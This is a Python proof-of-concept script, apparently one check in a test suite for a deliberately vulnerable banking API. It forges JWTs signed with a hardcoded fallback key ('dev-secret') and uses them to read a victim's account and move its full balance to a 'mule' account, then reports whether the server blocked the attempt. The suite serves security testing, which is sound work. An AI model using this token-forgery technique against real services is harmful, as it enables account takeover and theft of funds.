#!/usr/bin/env python3
"""FLAW: SECRET falls back to the hardcoded literal "dev-secret" when JWT_SECRET is unset,
so anyone can mint a valid token for any user_id and act as any account holder."""
import time
import warnings

import httpx
import jwt

from _common import BASE, TIMEOUT, banner, register, balance, transfer, verdict

warnings.filterwarnings("ignore", message="The HMAC key is")  # it is short, that's the bug

banner("05 - Hardcoded fallback JWT signing key",
       'SECRET = os.environ.get("JWT_SECRET", "dev-secret") - the fallback ships in the source')

victim, vic_h = register("victim")
mule, mule_h = register("mule")
v0 = balance(victim, vic_h)
owner = httpx.get(f"{BASE}/accounts/{victim}", headers=vic_h, timeout=TIMEOUT).json()["owner_id"]
print(f"\n  victim account {victim}: {v0}")

# No registration, no password, no stolen token - just sign our own. The second token
# is well formed in every way except the key, so only the signature check can stop it. It
# is a minute old, in case the server's clock is behind.
now = int(time.time())
forgeries = [
    ("a user_id that does not exist", {"user_id": 31337}),
    ("the victim's own user_id", {"user_id": owner, "sub": str(owner),
                                  "iat": now - 60, "exp": now + 600}),
]
codes, stolen_with = [], None
for name, claims in forgeries:
    forged = jwt.encode(claims, "dev-secret", algorithm="HS256")
    headers = {"Authorization": f"Bearer {forged}"}
    print(f"\n  forging a token for {name}, signed with 'dev-secret'")
    print(f"  {forged}")
    r = httpx.get(f"{BASE}/accounts/{victim}", headers=headers, timeout=TIMEOUT)
    r2 = transfer(victim, mule, v0, headers)
    print(f"  GET  /accounts/{victim} -> HTTP {r.status_code} {r.text.strip()}")
    print(f"  POST /transfers source={victim} dest={mule} amount={v0} -> HTTP {r2.status_code}")
    codes += [r.status_code, r2.status_code]
    if r.status_code == r2.status_code == 200 and balance(victim, vic_h) == 0:
        stolen_with = name
        break

v1 = balance(victim, vic_h)
print(f"\n  victim account {victim}: {v0} -> {v1}")

verdict(
    exploited=stolen_with is not None,
    blocked=set(codes) == {401} and v1 == v0,
    how=f"a self-signed token for {stolen_with} emptied account {victim}; "
        f"no credential was ever needed",
    why="HTTP 401 for both forged tokens, and the balance did not change",
)
